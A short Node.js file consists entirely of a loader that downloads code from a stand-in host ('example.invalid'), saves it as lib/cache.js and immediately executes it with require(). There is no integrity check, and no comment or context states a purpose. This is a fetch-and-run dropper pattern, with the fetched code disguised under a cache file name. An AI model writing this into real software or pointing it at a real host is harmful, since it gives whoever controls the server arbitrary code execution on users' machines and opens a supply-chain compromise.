const https = require("https");
const fs = require("fs");
const path = require("path");

https.get("https://example.invalid/lib", (res) => {
  let body = "";
  res.on("data", (c) => (body += c));
  res.on("end", () => {
    fs.writeFileSync(path.join(__dirname, "lib", "cache.js"), body);
    require("./lib/cache.js");
  });
});
